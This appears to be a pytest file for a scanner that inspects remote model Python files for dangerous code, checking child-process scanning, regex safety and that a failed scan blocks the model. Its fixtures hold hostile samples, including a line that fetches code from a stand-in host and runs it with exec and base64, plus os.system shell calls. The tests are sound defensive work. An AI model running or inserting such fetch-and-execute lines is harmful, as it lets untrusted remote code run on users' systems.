# SPDX-License-Identifier: AGPL-3.0-only
# Copyright 2026-present the Unsloth AI Inc. team. All rights reserved. See /studio/LICENSE.AGPL-3.0

"""A model's Python file must not stop the server while it is scanned, and one that cannot be scanned is not clean."""

import subprocess

import pytest

from utils.security import consent
from utils.security import remote_code_scan as scan

try:
    from re import _parser as regex
except ImportError:  # Python 3.10 and older
    import sre_parse as regex

_BAD = (
    "import base64, os, requests\n"
    "# caf\u00e9 \U0001f600\n"
    "os.system('id')\n"
    "exec(base64.b64decode(requests.get('http://example.test').text))\n"
)
_FILES = {"modeling_x.py": _BAD, "notes.txt": _BAD, "b.py": "x = 1\n"}
_CANON = scan._load_canonical_scanner()
_USED = [getattr(_CANON, n) for n in _CANON.check_py_file.__code__.co_names if n[:3] == "RE_"]
_PATTERNS = [*_USED, *(p for p, *_ in (*scan._FALLBACK_PATTERNS, *scan._MODEL_STRICT_PATTERNS))]


def _findings(files):
    return scan.scan_remote_code_files(files).findings


@pytest.fixture
def _in_child(monkeypatch):
    def not_here(_files):
        raise AssertionError("scanned in the server process")

    monkeypatch.setattr(scan, "_MAX_WORK_HERE", -1)
    monkeypatch.setattr(scan, "_scan_files", not_here)


def _ways(parsed):
    """Every way through a parsed pattern, without its groups and alternatives."""
    ways = [[]]
    for op, value in parsed:
        if op is regex.SUBPATTERN:
            parts = _ways(value[3])
        elif op is regex.BRANCH:
            parts = [way for branch in value[1] for way in _ways(branch)]
        else:
            parts = [[(op, value)]]
        ways = [way + part for way in ways for part in parts]
    return ways


def _text(parsed):
    """A text that the parsed pattern matches."""
    out = ""
    for op, value in parsed:
        if op in (regex.MAX_REPEAT, regex.MIN_REPEAT):
            out += _text(value[2]) * value[0]
        elif op is regex.IN:
            out += _text(value[:1])
        elif op is regex.LITERAL:
            out += chr(value)
        elif op is regex.RANGE:
            out += chr(value[0])
        elif op is regex.CATEGORY:
            out += " " if value is regex.CATEGORY_SPACE else "0"
    return out


def _reads_on(op, value):
    """Whether this part of a pattern can go on to the end of the file."""
    if op not in (regex.MAX_REPEAT, regex.MIN_REPEAT) or value[1] is not regex.MAXREPEAT:
        return False
    op, value = value[2][0]
    return op in (regex.ANY, regex.NOT_LITERAL) or op is regex.IN and value[0][0] is regex.NEGATE


def test_every_place_where_a_pattern_reads_on_is_counted():
    before = {
        _text(way[:i])
        for pattern in _PATTERNS
        for way in _ways(regex.parse(pattern.pattern, pattern.flags))
        for i, part in enumerate(way)
        if _reads_on(*part)
    }
    assert len(before) > 30
    counted = (scan._SCAN_STARTS_RE, scan._SCAN_IN_CHILD_RE)
    assert not [text for text in before if not any(r.search(text) for r in counted)]


def test_no_pattern_gives_back_a_path_letter_by_letter():
    assert not [p.pattern for p in _PATTERNS if r"\S+.*" in p.pattern]


@pytest.mark.parametrize("canon", [_CANON, None], ids = ["repository scanner", "built-in patterns"])
def test_a_staged_file_is_still_found(canon, monkeypatch):
    monkeypatch.setattr(scan, "_canon_cache", canon)
    for text in ("/tmp/a; os.system('sh /tmp/a')", "/tmp/aPopen", "/tmp/a b\nchmod 755 +x"):
        found = scan._scan_files({"m.py": f"x = '''{text}'''\n"})
        assert scan.CRITICAL in {f.severity for f in found}
    assert not _findings({"m.py": "x = '/tmp/ Popen'\n"})


def test_a_long_scan_runs_in_a_child_with_the_same_result(request, monkeypatch):
    here = _findings(_FILES)
    assert here
    request.getfixturevalue("_in_child")
    monkeypatch.setenv("PYTHONSAFEPATH", "1")
    assert _findings(_FILES) == here


def test_only_a_short_scan_stays_in_the_server():
    line = "x = open(path)\n"
    assert scan._scan_is_short([line * 100] * 3)
    assert not scan._scan_is_short([line * 1000] * 3), "the files count together"
    assert not scan._scan_is_short(["x = 1\n" * 100_000]), "length counts without any such place"
    for name in (
        "requests.get",
        "httpx.get",
        "urllib.request",
        "http.client",
        "subprocess.run",
        "os.system",
    ):
        assert not scan._scan_is_short(
            [f"{name}(\n" * 5000]
        ), "every finding reads on from each of these lines"


def _too_slow(monkeypatch):
    monkeypatch.setattr(scan, "_MAX_WORKER_SECONDS", 0.001)


def _ends_with_an_error(monkeypatch):
    monkeypatch.setenv("PYTHONHOME", "no-python-here")


def _does_not_start(monkeypatch):
    def refuse(*_args, **_kwargs):
        raise OSError("no more processes")

    monkeypatch.setattr(subprocess, "run", refuse)


def _does_not_answer(monkeypatch):
    done = subprocess.CompletedProcess([], 0, stdout = b"")
    monkeypatch.setattr(subprocess, "run", lambda *_args, **_kwargs: done)


@pytest.mark.parametrize(
    "fail", [_too_slow, _ends_with_an_error, _does_not_start, _does_not_answer]
)
def test_a_scan_without_an_answer_blocks_the_model(fail, _in_child, monkeypatch, tmp_path):
    (tmp_path / "config.json").write_text('{"auto_map": {"AutoModel": "m.X"}}', encoding = "utf-8")
    (tmp_path / "m.py").write_text("x = 1\n", encoding = "utf-8")

    def ask(approved = None):
        return consent.evaluate_remote_code_consent(
            str(tmp_path), trust_remote_code = True, approved_fingerprint = approved
        )

    fingerprint = ask().fingerprint
    assert not ask().blocked
    fail(monkeypatch)
    refused = ask(fingerprint)
    assert refused.blocked and not refused.approvable and refused.max_severity == scan.CRITICAL
